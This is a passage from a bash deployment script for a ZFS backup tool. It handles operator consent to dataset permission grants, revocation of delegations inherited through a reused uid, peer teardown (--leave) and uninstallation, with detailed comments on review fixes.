            echo "!!!   collector asks for now:    ${_want:-(nothing -- the host's whole estate)}" >&2
            die "refusing to offer a grant computed from a draft that predates the current request. Review it and re-draft: rm $sfile $sfile.request, then re-run this --join (or edit the draft manually if its contents are still what you mean, and re-run --commit-scope=$label)."
        fi
        fi
    fi

    while :; do
        echo
        echo "Proposed backup scope for '$label':"
        echo "------------------------------------------------------------"
        awk '/^# ==========================================================/{exit} {print}' "$sfile"
        echo "------------------------------------------------------------"
        # 1. What the collector did NOT say. Without this line the proposal
        #    reads as a considered selection rather than "everything I have".
        if [ -z "${PEER_JOIN_DATASETS:-}${PEER_JOIN_REQUESTED:-}" ]; then
            echo "!!! The collector named NO dataset -- it gave only a target"
            echo "!!! (--target=${PEER_JOIN_TARGET:-?}). So this proposal is the"
            echo "!!! WHOLE estate of this host, not a selection made for you."
        else
            echo ">>> Collector asked for: ${PEER_JOIN_DATASETS:-}${PEER_JOIN_REQUESTED:-}"
        fi
        # 2. The magnitude, before the question. A measurement that failed is
        #    not a small scope -- it is no scope, and the join stops here
        #    rather than asking the operator to consent to a number nobody
        #    could compute.
        _js_sum=$(join_scope_summary "$sfile")             || die "refusing to ask for consent: $_js_sum"
        read -r _js_n _js_g _js_b <<< "$_js_sum"
        # The exact set behind that number, captured HERE, so what the operator
        # accepts is what do_commit_scope must find when it grants. Re-reading
        # the pool between the two is the whole hole this closes.
        _js_set=$(join_scope_enumerate "$sfile")             || die "refusing to ask for consent: $_js_set"
        echo ">>> Accepting will grant account ${PEER_JOIN_ACCOUNT:-?} the rights"
        echo ">>>   snapshot,destroy,mount,send,hold,release,bookmark"
        echo ">>> on $_js_n dataset(s), including $_js_g VM volume(s), totalling $(join_human_bytes "$_js_b")."
        echo "------------------------------------------------------------"
        # 3. A consent reflex cannot give. Typing the count is trivial for
        #    anyone who read the line above, and impossible to do by habit.
        read -rp "Type the dataset count ($_js_n) to ACCEPT, [e]dit, [n] abort: " choice \
            || die "join interrupted before scope acceptance"
        case "$choice" in
            "$_js_n")
                # Bind the accepted count AND the accepted set to the grant.
                # do_commit_scope refuses if either has moved since the number
                # above was printed, BEFORE its first zfs allow.
                JOIN_ACCEPTED_COUNT="$_js_n" JOIN_ACCEPTED_SET="$_js_set"                     do_commit_scope "$label"
                join_scope_is_committed "$label" \
                    || die "scope grant finished without a matching hash read-back"
                log "scope accepted and committed for '$label'"
                return 0
                ;;
            e|E|edit|EDIT)
                editor="${VISUAL:-${EDITOR:-vi}}"
                $editor "$sfile" \
                    || die "editor '$editor' failed; scope was not committed"
                do_commit_scope_check "$label"
                ;;
            n|N|nie|NIE|q|Q)
                die "scope was not accepted; no ZFS grant was committed"
                ;;
            *)
                warn "type the dataset count to accept, e to edit, or n to stop"
                ;;
        esac
    done
}

# U42 (owner 2026-10-20): ZFS keeps a delegation by NUMERIC uid. An account removed
# while its grants stayed (a --leave stopped halfway, a hand userdel) leaves them on
# the datasets; the next account created on this host usually gets the same first free
# uid and silently INHERITS them -- destroy/receive on another relationship's data,
# the delegated-account isolation broken without a word. A brand-new account has no
# legitimate grant anywhere, so whatever `zfs allow` shows for it right after useradd
# is inherited: listed, revoked, and the run refuses if it cannot revoke.
#
# REV-20261021-163: a read that fails is NOT "no grant". The inventory and every ACL are
# captured and their status checked (no process substitution, no `zfs allow | grep` that
# turns a failed read into "no match"). Any failure -- list, allow, unallow -- removes the
# account just created and stops: a re-run creates it again and checks again, whereas an
# account left behind would be "already exists, leaving it alone" and skip this check.
#
# REV-20261021-165: the rollback NEVER deletes the home. `useradd -m` creates it only
# when it is absent and `userdel -r` deletes whatever is there; whether this run created
# it cannot be proven (a check before useradd races with anything that creates the path
# in between -- the reviewer's counterexample to the first fix). So the rollback removes
# the account only, names the home it leaves, and says how to remove it by hand once
# someone has looked. A re-run's `useradd -m` reuses the directory.
new_account_drop_inherited_grants() {   # <account just created> <its home path>
    local account="$1" uid ds found="" list acl
    NEW_ACCOUNT_HOME="${2:-}"
    uid="$(id -u "$account" 2>/dev/null)"
    if ! list="$(zfs list -H -o name -t filesystem,volume)"; then
        new_account_abort "$account" "$uid" "could not list the datasets (zfs list failed) to check it for inherited zfs delegations"
    fi
    while IFS= read -r ds; do
        [ -n "$ds" ] || continue
        if ! acl="$(zfs allow "$ds")"; then
            new_account_abort "$account" "$uid" "could not read the zfs delegations on $ds (zfs allow failed)"
        fi
        printf '%s\n' "$acl" | grep_q -E "^[[:space:]]+user $account " || continue
        found="$found $ds"
    done <<< "$list"
    [ -n "$found" ] || return 0
    warn "new account $account INHERITED zfs delegations of a removed account with the same uid ($uid) on:$found -- revoking them; a new account starts with no rights"
    for ds in $found; do
        zfs unallow -u "$account" "$ds" 2>/dev/null \
            || new_account_abort "$account" "$uid" "could not revoke the inherited delegation of $account on $ds -- revoke it manually: zfs unallow -u $uid $ds"
    done
    log "revoked inherited delegations of $account on:$found"
}
new_account_abort() {   # <account> <uid> <reason> -- never returns; reads NEW_ACCOUNT_HOME
    local kept=" Its home ${NEW_ACCOUNT_HOME:-(path unknown)} is left in place -- a rollback never deletes a directory it cannot prove it created. Look at it; if it holds only what useradd copied from /etc/skel, remove it manually (rm -r ${NEW_ACCOUNT_HOME:-<home>})."
    if userdel "$1" >/dev/null 2>&1; then
        die "new account $1 (uid $2): $3 -- the account was removed again.$kept Fix it and re-run."
    fi
    die "new account $1 (uid $2): $3 -- and removing the account failed too: run 'userdel $1' manually BEFORE re-running (a re-run would take the existing account as already checked).$kept"
}

# REV-20261021-164: during --leave a dataset is "gone" only on ZFS's own word for it
# ("dataset does not exist"). Any other failure of the read -- permission, a pool not
# imported, a broken zfs -- is unknown, and --leave stops with <what-is-left> instead of
# skipping that dataset's revoke or verification and going on to userdel.
leave_ds_exists() {   # <label> <dataset> <what-is-left> -> 0 exists, 1 does not exist; dies otherwise
    local rc=0
    zfs_ds_presence "$2" || rc=$?
    case "$rc" in 0) return 0 ;; 1) return 1 ;; esac
    die "refusing --leave='$1': could not tell whether $2 exists (zfs list: $ZFS_READ_ERR) -- an unreadable dataset is not a gone one. $3"
}

do_leave() {
    local label="$1"
    [ -n "$label" ] || die "internal: do_leave needs a label"
    local mpath; mpath=$(peer_manifest_path "$label")
    [ -r "$mpath" ] || die "no join manifest for '$label' at $mpath -- nothing to leave (was --join even run here under this label?)"
    record_load manifest "$mpath"
    [ "${PEER_JOIN_ROLE:-}" = pull ] \
        || die "'$label' is role=${PEER_JOIN_ROLE:-?} -- --leave only tears down the PULL side (a scope-granted account on this host); a push peer's teardown is --unpair on the COLLECTOR, which owns that receive delegation"
    local account="${PEER_JOIN_ACCOUNT:-}"
    [ -n "$account" ] || die "internal: manifest for '$label' has no account recorded"

    # A RESTORE GRANT GOES WITH THE COLLECTOR (campaign 2026-10-22, pve9): after
    # --allow-restore=<label> the same account also holds create/receive/rollback
    # there, --leave revoked only the copy grant, and its residue check then refused
    # -- every delete-relation after a restore stopped half-way on the source. The
    # collector is leaving, so its restore consent is taken back first, by the very
    # revocation --deny-restore performs (record, delegation, paused writers).
    if [ -f "$(restore_grant_path "$label")" ] || [ -f "$(restore_revoke_path "$label")" ]; then
        log "leave: '$label' still holds a restore grant on this host -- taking it back first (as --deny-restore=$label)"
        DENY_RESTORE_LABEL="$label"
        do_deny_restore
    fi

    if [ "${PEER_JOIN_AS:-}" = root ]; then
        log "'$label' joined with --as=root -- no delegated account or grant to remove here; just cleaning up state"
    else
        # REV-20260804-040: the durable principal binding is the ONLY thing
        # --leave may revoke by -- never a scan of `zfs allow`'s output. A
        # dataset can carry more than one numeric/unknown principal (another
        # relationship's own orphan, a second live delegated account); "the
        # first unknown uid" or "any numeric grant" is not evidence of
        # OWNERSHIP, and REV-20260804-039 F3's own first attempt at this
        # (commit 1f6ca0b) revoked and residue-checked exactly that way --
        # caught before merge, not live, but the review that caught it is
        # correct that it could have taken another relationship's access
        # with it.
        local uid=""
        if id "$account" >/dev/null 2>&1; then
            local live_uid; live_uid=$(id -u "$account")
            if [ -n "${PEER_JOIN_ACCOUNT_UID:-}" ]; then
                [ "$live_uid" = "$PEER_JOIN_ACCOUNT_UID" ] \
                    || die "refusing --leave='$label': account '$account' is uid $live_uid, but the manifest recorded uid $PEER_JOIN_ACCOUNT_UID at join/commit time -- name/uid drift (account recreated under the same name?) is a collision signal, not something to tear down through. Resolve manually: confirm which uid actually owns this relationship, fix the manifest, then retry. Nothing has been changed."
                uid="$live_uid"
            else
                # Legacy manifest (joined before this field existed) and the
                # account is still live -- safe to capture and use now,
                # exactly as do_commit_scope does at grant time.
                uid="$live_uid"
                log "recording uid $uid for account '$account' before teardown (legacy relationship, no uid was on file)"
            fi
        elif [ -n "${PEER_JOIN_ACCOUNT_UID:-}" ]; then
            uid="$PEER_JOIN_ACCOUNT_UID"
            warn "account '$account' already gone -- using the manifest-recorded uid $uid (never a guess) to find and revoke its grant"
        else
            die "refusing --leave='$label': account '$account' is already gone AND no uid was ever recorded for it (a legacy relationship joined before this field existed, never committed since). There is no durable identifier left to safely find its grant among possibly several numeric/unknown principals on these datasets -- guessing was REV-20260804-039 F3's own first, wrong attempt at this. Resolve manually: 'zfs allow <dataset>' on each of: ${PEER_JOIN_GRANTED_DATASETS:-<none recorded>} -- identify which numeric uid is actually this relationship's (system logs, /var/log/auth.log around when the account was removed, etc.), then 'zfs unallow -u <that uid> <dataset>' yourself before removing $mpath manually. Nothing has been changed."
        fi

        local -a datasets=(${PEER_JOIN_GRANTED_DATASETS:-})
        local -a held=()
        local ds acl hrc
        local left_none="Nothing has been changed."
        local left_some="Grants already revoked where that succeeded; the account, its key and the manifest are left in place -- fix the zfs read and re-run --leave='$label'."
        for ds in "${datasets[@]}"; do
            [ -n "$ds" ] || continue
            leave_ds_exists "$label" "$ds" "$left_none" || continue
            hrc=0; commit_scope_dataset_held "$ds" || hrc=$?
            case "$hrc" in
                0) held+=("$ds") ;;
                1) ;;
                *) die "refusing --leave='$label': could not read the snapshots or holds of $ds -- an unreadable hold is not 'no hold'. $left_none" ;;
            esac
        done
        if [ "${#held[@]}" -gt 0 ]; then
            die "refusing --leave='$label': ${held[*]} has an in-flight transfer hold ($COMMIT_SCOPE_HOLD_TAG) -- revoking access now would strand that resume with no way to release its own hold. Retry once the transfer completes; nothing has been changed."
        fi

        # Mirror of do_commit_scope's grant list, `mount` included -- revoke
        # exactly what was granted, or a leave leaves a permission behind.
        local perms="snapshot,destroy,mount,send,hold,release,bookmark"
        for ds in "${datasets[@]}"; do
            [ -n "$ds" ] || continue
            if ! leave_ds_exists "$label" "$ds" "$left_some"; then
                log "leave: $ds no longer exists on this host -- nothing to revoke"
                continue
            fi
            if zfs unallow -u "$uid" "$perms" -- "$ds" 2>/dev/null; then
                log "leave: revoked ($perms) on $ds from uid $uid ($account)"
            else
                warn "leave: could not revoke uid $uid's grant on $ds -- check manually: zfs allow $ds"
            fi
        done

        # Verify before userdel, not after -- a grant that survives the loop
        # above (permission denied, a property-level grant unallow -u didn't
        # reach, etc.) must stop this here, not be discovered later as a
        # residue nobody was looking for. Matches ONLY this relationship's
        # exact bound uid, or the exact account name (a drift/collision
        # signal if it still shows under some OTHER uid) -- never "any
        # numeric grant", which would false-positive on a second legitimate
        # delegated account sharing the same dataset.
        local -a residual=()
        for ds in "${datasets[@]}"; do
            [ -n "$ds" ] || continue
            leave_ds_exists "$label" "$ds" "$left_some" || continue
            # REV-20261021-164: the ACL is captured and its read checked -- a failed
            # `zfs allow` piped into grep read as "no grant left" and opened userdel.
            acl="$(zfs allow "$ds" 2>&1)" \
                || die "refusing --leave='$label': could not read the zfs delegations on $ds to verify that uid $uid ($account) has none left (zfs allow: ${acl%%$'\n'*}) -- an unreadable ACL is not an empty one. $left_some"
            printf '%s\n' "$acl" | grep_q -E "(^|[[:space:]])user (${uid}|\(unknown: ${uid}\)|${account})([[:space:],]|$)" \
                && residual+=("$ds")
        done
        if [ "${#residual[@]}" -gt 0 ]; then
            die "refusing to proceed: ${residual[*]} still show a grant for uid $uid or account '$account' after the revoke attempt above -- resolve manually ('zfs allow <dataset>' to see exactly what, 'zfs unallow -u $uid <dataset>' to remove it), then re-run --leave='$label'. Account (if it still exists) and key left in place."
        fi

        if id "$account" >/dev/null 2>&1; then
            revoke_quiesce_grant "$account"
            passwd -l "$account" >/dev/null 2>&1 || true
            # K6: one retry after ending the account's processes again -- the
            # first userdel can still meet the tail of the last session.
            leave_end_account_processes "$account" \
                || warn "leave: '$account' still has processes after the wait ($(pgrep -u "$account" 2>/dev/null | tr '\n' ' ')) -- userdel will say what holds it"
            userdel -r "$account" 2>&1 \
                || { sleep 2; leave_end_account_processes "$account"; userdel -r "$account" 2>&1; } \
                || die "userdel -r $account failed -- its ZFS grants are already revoked and verified gone; resolve the account removal manually, then re-run --leave='$label' to finish cleaning up state"
            log "leave: removed account '$account' (uid $uid) and its home directory"
            # REV-20261202-B03 round 3: a record's ACL names the UID, and the next
            # useradd may take this one. Re-protect now: a record naming the gone
            # account resolves to no UID and becomes root-only.
            record_protect_all "${CLIENTS_DIR:-/etc/zfs-snapshot-all/clients}" >/dev/null || :
        else
            log "leave: account '$account' (uid $uid) already gone; its orphaned grant is now cleared"
        fi
    fi

    # The draft scope has THREE files, not two: .scope, .scope.sha256 and the
    # .scope.request beside them holding what the collector asked for. The
    # refusal path a few hundred lines up already knows they travel together --
    # it tells the operator "rm $sfile $sfile.request" -- and this cleanup did
    # not. Measured on pve9 after a full --leave, 2026-09-03: pve10.scope.request
    # survived, naming a dataset that no longer existed, for a relationship that
    # no longer existed.
    rm -f "$mpath" "$(peer_scope_path "$label")" "$(peer_scope_granted_hash_path "$label")" \
          "$(peer_scope_path "$label").request"
    log "leave: removed the join manifest and any scope file/hash/request for '$label'"

    # THE PAIR GATE'S STATE DIRECTORY, which --leave used to leave behind while
    # saying "fully torn down". Found on pve1 and pve2 tearing the lab down,
    # 2026-08-30: clean-relationships.sh immediately called the same label an
    # ORPHAN, so the package contradicted itself one command apart, and an
    # operator who follows the documented teardown is then told there is
    # residue -- which trains them to ignore the audit.
    #
    # The concrete part is worse than the noise. The directory is group-owned
    # by the account this function has just deleted (measured: drwxrwsr-x,
    # group 1001, setgid, and the very next --join on that host was handed uid
    # 1001 again). A later, unrelated relationship therefore inherits group
    # write on ANOTHER label's gate directory -- the one holding its `disabled`
    # marker, which is the hard-disable boundary.
    #
    # Removed only when EMPTY, and that is not timidity: a non-empty gate dir
    # holds live state for this label (a disable somebody set), and deleting
    # that silently would lift a block this command was never asked to lift.
    # It is named instead.
    local gdir="$PAIR_GATE_STATE_DIR/$label"
    if [ -d "$gdir" ]; then
        if rmdir "$gdir" 2>/dev/null; then
            log "leave: removed the pair-gate state directory $gdir"
        else
            # Named by what is there, not guessed (lab 2026-11-05): the same directory is
            # also the state of a local relationship of that name, whose pause marker is
            # `paused` -- the old "a disable marker, most likely" called that a disable.
            warn "leave: $gdir is not empty, so it was left in place -- it holds: $(ls -A "$gdir" 2>/dev/null | tr '\n' ' ')('disabled' = this pair's gate disable; 'paused' = the pause of this host's own relationship '$label', which uses the same directory). Look before removing anything: ls -la $gdir"
        fi
    fi
    log "leave: '$label' fully torn down on this host. Nothing done on the collector -- see --unpair there."
}

if [ "$COMMIT_SCOPE_MODE" -eq 1 ]; then
    do_commit_scope "$COMMIT_SCOPE_LABEL"
    exit 0
fi

# SAME RULE, and the lab supplied the evidence. --leave ran behind all seven
# phases, so tearing a relationship off a host PULLED THE REPO on the machine
# being torn down; a checkout on a branch could not be left at all. On an
# ordinary host it succeeded instead, having rewritten notify-fail.sh and added
# host cron lines on the way out -- the same surprise the --commit-scope move
# was made to end.
#
# Safe this early for the same reason: do_leave reads the manifest, revokes by
# the recorded uid, removes the account and deletes state files. Nothing it
# touches is built by the phases; it needs root, zfs and userdel, which are
# properties of the host.
# do_uninstall -- the inverse of a plain deploy (first install, 2026-11-04: there
# was none, and a from-zero lab test had to clean a host by hand).
#
# RELATIONSHIPS AND PAIRINGS ARE NOT TORN DOWN HERE. Each has its own verb with
# its own guards -- delete-relation (the collector's record, cron and grants),
# --leave (a joined peer account: holds, residue check by uid), --unpair -- and a
# second copy of those guards in here would be the one that drifts. While any is
# left, --uninstall prints the verbs and refuses --yes, so it never strands a
# relationship whose other side still runs.
#
# What it removes is what Phase 2-8 put on the host, recognised by what deploy.sh
# itself wrote: the two named cron blocks, accounts whose GECOS is the one
# useradd here gives them, the files at the paths the phases use. It never
# touches a dataset, a snapshot, a package, known_hosts, or the checkout it runs
# from (named at the end, for rm by hand). Re-running after a partial failure
# finishes the rest: every step treats "already gone" as done.
UNINSTALL_ACCOUNT_GECOS="zfs-snapshot-all delegated backup account"
# add-client --local-user creates this one on a collector (lab, 2026-11-05: pve9
# and pve9b carry otheracct and bkp, which the first version did not recognise).
UNINSTALL_COLLECTOR_GECOS="zfs-snapshot-all collector account"
UNINSTALL_PEER_GECOS="zfs-snapshot-all peer account for "
uninstall_last_state() {   # <record> -> the last STATE= value
    sed -n 's/^STATE=//p' "$1" 2>/dev/null | tail -1
}
uninstall_source_pending() {   # <record> -> the peer whose source half delete-relation still owes, or nothing; rc 1 = no such field at all
    grep -q '^SOURCE_LEAVE_PENDING=' "$1" 2>/dev/null || return 1
    sed -n 's/^SOURCE_LEAVE_PENDING=//p' "$1" 2>/dev/null | tail -1 | tr -d "'\""
}
do_uninstall() {
    local yes="$1" f st gecos blockers="" acct accounts="" peers="" p ds list acl
    local clients="${CLIENTS_DIR:-/etc/zfs-snapshot-all/clients}"
    local link="${ZFS_CMD_LINK:-/usr/local/bin/zfs-backup}"
    local gate="${PAIR_GATE_PATH:-/usr/local/sbin/zfs-pair-gate}"
    local helper="${QUIESCE_HELPER_PATH:-/usr/local/sbin/zfs-quiesce-helper}"
    local qallow="${QUIESCE_ALLOW_DIR:-/etc/zfs-quiesce-allow}"
    local scripts="${HOST_SCRIPTS_DEST:-/root/scripts}"
    local etc_dir="${UNINSTALL_ETC_DIR:-/etc/zfs-snapshot-all}"
    local files=() dirs=() s

    # --- what blocks it --------------------------------------------------------
    for f in "$clients"/*.conf; do
        [ -f "$f" ] || continue
        st=$(uninstall_last_state "$f")
        # U1 / REV-20261116-B02 F1: a delete-relation that stopped at its source half leaves
        # STATE=removed AND the record it needs for the retry -- that is still a relationship.
        # Only a record that SAYS its source half is done (SOURCE_LEAVE_PENDING present and
        # empty) is history. Without the field (an older release, or a bare remove-client)
        # nothing proves the source was left: blocked too, and delete-relation sorts it out --
        # it asks the source, and a source holding nothing of ours frees the name.
        if [ "$st" = removed ]; then
            if ! p=$(uninstall_source_pending "$f"); then
                blockers="$blockers
    relationship $(basename "$f" .conf) (removed here; the record does not say whether the source's half was done): zfs-backup.sh delete-relation $(basename "$f" .conf) --yes  (it checks the source; if that host is gone for good: --keep-source)"
                continue
            elif [ -n "$p" ]; then
                blockers="$blockers
    relationship $(basename "$f" .conf) (removed here, the source's half on $p is not done): zfs-backup.sh delete-relation $(basename "$f" .conf) --yes"
                continue
            fi
        fi
        case "$st" in removed|"") continue ;; esac
        blockers="$blockers
    relationship $(basename "$f" .conf) (STATE=$st): zfs-backup.sh delete-relation $(basename "$f" .conf) --yes"
    done
    for f in "$PEER_STATE_DIR"/*.conf; do
        [ -f "$f" ] || continue
        p=$(basename "$f" .conf)
        st=$(sed -n 's/^PEER_JOIN_ROLE=//p' "$f" 2>/dev/null | tail -1)
        if [ "$st" = pull ]; then
            blockers="$blockers
    joined peer $p (this host is its source): deploy.sh --leave=$p"
        else
            blockers="$blockers
    pairing $p ($f): remove the relationship that uses it (delete-relation), or deploy.sh --unpair --peer=<its address>"
        fi
    done
    while IFS=: read -r acct _ _ _ gecos _; do
        case "$gecos" in
            "$UNINSTALL_ACCOUNT_GECOS"|"$UNINSTALL_COLLECTOR_GECOS") accounts="$accounts $acct" ;;
            "$UNINSTALL_PEER_GECOS"*) peers="$peers $acct" ;;
        esac
    done < <(getent passwd)
    for acct in $peers; do
        blockers="$blockers
    peer account $acct: deploy.sh --leave=${acct#zfsbackup-}"
    done

    # --- what it would remove --------------------------------------------------
    for s in alert-env notify-fail notify-warn alert-digest check-pool-capacity capacity-guard growth-guard; do
        files+=("$scripts/$s.sh")
    done
    files+=("${ALERT_CONF:-/etc/zfs-alert.conf}" "${LOGROTATE_CONF:-/etc/logrotate.d/zfs-snapshot-all}" "$gate" "$helper")
    # REV-20261214-B16: the PC speaker load file of --enable-beep, only when it is ours.
    beep_file_ours "$(beep_file_path)" && files+=("$(beep_file_path)")
    # pairing: deploy.sh's outdir for peer packages (they carry keys); zfs-snap:
    # lib-zfs-snap.sh's link-tuning cache (both found left behind, lab 2026-11-05).
    dirs=("$qallow" "$etc_dir" "$scripts/pairing" "${UNINSTALL_LINKTUNE_DIR:-/var/lib/zfs-snap}" "${ALERT_SHARED_DIR:-/var/lib/zfs-snapshot-all}" "${CRON_INVENTORY_DIR:-/var/lib/zfs-snapshot-all-inventory}" "${GROWTH_VERDICTS_DIR:-/var/lib/zfs-growth-verdicts}" "${UPDATE_STATE_DIR:-/root/.zfs-snapshot-all-update-state}" "${PAUSE_STATE_DIR:-/root/.zfs-snapshot-all-pause-state}")

    log "PLAN (--uninstall) on $(hostname):"
    log "  cron: the $CRON_HOST_BLOCK and zfs-backup-managed blocks of root$(for acct in $accounts; do printf ', %s' "$acct"; done)"
    for acct in $accounts; do
        log "  account $acct: its zfs delegations on every dataset, its quiesce grant, its logrotate stanza, then userdel -r (home /home/$acct)"
    done
    [ -L "$link" ] && log "  link $link -> $(readlink "$link")"
    for f in "${files[@]}"; do [ -e "$f" ] && log "  file $f"; done
    for f in "${dirs[@]}"; do [ -e "$f" ] && log "  directory $f (whole)"; done
    [ -d "$PEER_KEY_DIR" ] && log "  directory $PEER_KEY_DIR, if empty"
    getent group zfsalert >/dev/null 2>&1 && log "  group zfsalert"
    log "  KEPT: every dataset and snapshot, installed packages, /root/.ssh/known_hosts, the logs ($scripts/*.log, ~/.zfs-tui), and the checkout ${REPO_DIR} (remove it by hand: rm -rf ${REPO_DIR})"

    if [ -n "$blockers" ]; then
        warn "refusing --uninstall: this host still takes part in relationships -- remove each with its own verb first:$blockers"
        warn "  Nothing was changed."
        return 1
    fi
    if [ "$yes" -ne 1 ]; then
        log "plan only. Re-run with --yes to remove the above."
        return 0
    fi

    # --- doing it: cron first, so nothing new starts while the rest goes ------
    # lib-cron's lock lives under the state dir removed below, so a re-run after
    # a finished or partial uninstall found it gone and refused (lab, 2026-11-05).
    # Recreated here for this step; it goes again with that directory.
    mkdir -p "$CRON_LOCK_DIR" || die "--uninstall: could not create the cron lock directory $CRON_LOCK_DIR"
    for acct in root $accounts; do
        for s in "$CRON_HOST_BLOCK" zfs-backup-managed; do
            cron_block_remove "$acct" "$s" || die "--uninstall: could not remove the $s cron block of $acct: $CRON_ERR -- nothing after this step was done; fix it and re-run"
        done
    done
    log "removed the tool's cron blocks (root$(for acct in $accounts; do printf ', %s' "$acct"; done))"
    for acct in $accounts; do
        list=$(zfs list -H -o name -t filesystem,volume) || die "--uninstall: zfs list failed -- could not find $acct's delegations; nothing more was changed"
        while IFS= read -r ds; do
            [ -n "$ds" ] || continue
            acl=$(zfs allow "$ds") || die "--uninstall: could not read the zfs delegations on $ds -- $acct kept"
            printf '%s\n' "$acl" | grep_q -E "^[[:space:]]+user $acct " || continue
            zfs unallow -u "$acct" "$ds" || die "--uninstall: zfs unallow -u $acct $ds failed -- $acct kept"
            log "revoked $acct's delegation on $ds"
        done <<< "$list"
        revoke_quiesce_grant "$acct" || die "--uninstall: the quiesce grant of $acct could not be removed -- $acct kept"
        rm -f "${LOGROTATE_CONF:-/etc/logrotate.d/zfs-snapshot-all}-$acct"
        leave_end_account_processes "$acct" || die "--uninstall: $acct still has processes -- not removed; re-run once they end"
        userdel -r "$acct" >/dev/null 2>&1 || userdel "$acct" || die "--uninstall: userdel $acct failed"
        log "removed account $acct"
    done
    if [ -L "$link" ]; then rm -f "$link" && log "removed $link"; fi
    for f in "${files[@]}"; do
        [ -e "$f" ] || continue
        rm -f "$f" || die "--uninstall: could not remove $f"
        log "removed $f"
    done
    for f in "${dirs[@]}"; do
        [ -e "$f" ] || continue
        rm -rf "$f" || die "--uninstall: could not remove $f"
        log "removed $f"
    done
    [ -d "$PEER_KEY_DIR" ] && rmdir "$PEER_KEY_DIR" 2>/dev/null && log "removed $PEER_KEY_DIR (empty)"
    # deploy.sh creates the group; a member left in it (lab 2026-11-05: root, put
    # there by hand) is no reason to keep it -- the queue it guarded is gone.
    if getent group zfsalert >/dev/null 2>&1; then
        s=$(getent group zfsalert | cut -d: -f4)
        groupdel zfsalert || die "--uninstall: groupdel zfsalert failed"
        log "removed group zfsalert${s:+ (its members were: $s)}"
    fi
    log "uninstalled. Left on purpose: datasets, snapshots, packages, logs, and ${REPO_DIR} (rm -rf ${REPO_DIR})"
}

if [ "$UNINSTALL_YES" -eq 1 ] && [ "$UNINSTALL_MODE" -eq 0 ]; then
    die "--yes only goes with --uninstall"
fi
if [ "$UNINSTALL_MODE" -eq 1 ]; then
    [ "$(id -u)" -eq 0 ] || die "--uninstall must run as root (it reads and edits other accounts' crontabs)"
    do_uninstall "$UNINSTALL_YES" || exit 1
    exit 0
fi

if [ "$LEAVE_MODE" -eq 1 ]; then
    do_leave "$LEAVE_LABEL"
    exit 0
fi

# --leave BELONGS HERE TOO and is NOT moved yet, because moving it the obvious
# way is how the dispatch above broke.
#
# Measured 2026-08-30, tearing the lab down: `--leave` runs behind all seven
# phases, so it PULLS THE REPO on the machine being torn down. A checkout on a
# branch could not be left at all --
#
#     Phase 2: deploy the repo into /root/scripts/zfs-snapshot-all
#     fatal: Not possible to fast-forward, aborting.
#     FATAL: git pull --ff-only failed
#
# -- the teardown blocked by a code UPDATE it never needed, on the one host the
# command exists to disentangle. On an ordinary host it succeeds instead,
# having rewritten notify-fail.sh and added host cron lines on the way out.
#
# AND THE DISPATCH ABOVE DOES NOT WORK. Measured the same day, on pve2 running
# main:
#
#     ./deploy.sh --commit-scope=nieistnieje
#     ./deploy.sh: line 3388: do_commit_scope: command not found
#
# bash defines functions as it reads, and do_commit_scope is defined at ~5921 --
# after this point. The 2026-08-26 move traded "provisions when it shouldn't"
# for "does not run at all", and nothing caught it because --join reaches
# do_commit_scope from its own dispatch at the foot of the file, where the
# definition already exists.
#
# The bounded fix is to move the definitions above this point, and it is not a
# one-liner: the closure is 8 functions (commit_scope_dataset_held,
# do_commit_scope, join_scope_is_committed, join_scope_enumerate,
# join_scope_summary, join_human_bytes, guided_join_scope, do_leave) plus the
# declarations they read -- COMMIT_SCOPE_HOLD_TAG above all, which is what
# decides whether a dataset is held before its grant is taken away. Moving the
# functions without it would leave that tag empty at call time.
#
# So --leave stays at the foot, where it WORKS, until that move is made
# deliberately.

# ------------------------------------------------------------------------------
# QUIET HOST PHASES (owner note 18, 2026-09-24). The one-command form and the
# wizard call deploy.sh up to three times in one enrolment (--pair, the remote
# --join, the --draft-config refresh), and each call printed phases 1-7 in full:
# ~250 lines in which the one thing the operator had to act on was lost. With
# DEPLOY_PHASES_QUIET=1 (set only by those callers) the phases go to a log file
# and the screen gets one line plus any warning. A failure inside the phases is
# not hidden: the EXIT trap puts the output back and prints the log's tail.
# If an EXIT trap is already set, quiet mode stays OFF rather than replace it.
PHASES_QUIET_ON=0
phases_unquiet() {   # [tail] -> restore stdout/stderr; with "tail" show the end of the log
    [ "$PHASES_QUIET_ON" = 1 ] || return 0
    exec 1>&7 2>&8 7>&- 8>&-
    PHASES_QUIET_ON=0
    if [ "${1:-}" = tail ]; then
        echo "!!! host deployment phases did not finish -- last lines of $PHASES_LOG:" >&2
        tail -n 25 "$PHASES_LOG" >&2
    fi
}
if [ "${DEPLOY_PHASES_QUIET:-0}" = 1 ] && [ -z "$(trap -p EXIT)" ]; then
    PHASES_LOG=$(mktemp /tmp/zfs-deploy-phases.XXXXXX 2>/dev/null) || PHASES_LOG=""
    if [ -n "$PHASES_LOG" ]; then
        exec 7>&1 8>&2 >"$PHASES_LOG" 2>&1
        PHASES_QUIET_ON=1
        trap 'phases_unquiet tail' EXIT
    fi
fi
# #55 (2026-11-24): a relay with a personal mailbox password went to the wrong `pve0` --
# two firms' hosts share the short name. Before anything (password included) this host
# names itself: FQDN, addresses, firm (alerts.site). On a terminal the operator confirms;
# without one (--smtp-password-file, automation) it is only printed, as before.
if [ -n "$SMTP_RELAY" ] && [ "$CHECK_ONLY" -eq 0 ]; then
    smtp_confirm_host
fi
# --smtp-relay: the password is asked for now, before anything on the host changes.
if [ -n "$SMTP_RELAY" ] && [ -n "$SMTP_USER" ] && [ "$CHECK_ONLY" -eq 0 ]; then
    smtp_read_password
fi
if [ -n "$SMTP_RELAY" ] && [ "$CHECK_ONLY" -eq 0 ]; then
    smtp_relay_preflight
fi

log "Phase 1: dependencies"
# ------------------------------------------------------------------------------
# The list below is derived from what the package's scripts ACTUALLY invoke, not
# from memory -- re-derive it with:
#   grep -ohE '\b(zfs|mbuffer|pigz|zstd|ssh|flock|mail|hostname|md5sum)\b' *.sh | sort -u
# and keep this table in step. Severity decides what a miss costs:
#
#   required     -- the package cannot work at all; missing => FATAL
#   compression  -- only jobs using -z/-Z/-g need it, but -z is on almost every
#                   real cron line, so treat a miss as loud
#   optional     -- degrades a feature, not the core; missing => warning
#
MISSING_OPTIONAL=""
MISSING_REQ=""; MISSING_OPT=""    # apt packages of the missing commands, by severity (B35 F5)

# B35 (#232-#235, a fresh PVE 6.4 / Debian 10 host 2026-12-18): what --check-only did not see.
# The paths are variables so test/install/run.sh can point the functions at a fixture.
PVE_DIR=/etc/pve
APT_LISTS_DIR=/var/lib/apt/lists
APT_SOURCES=/etc/apt/sources.list
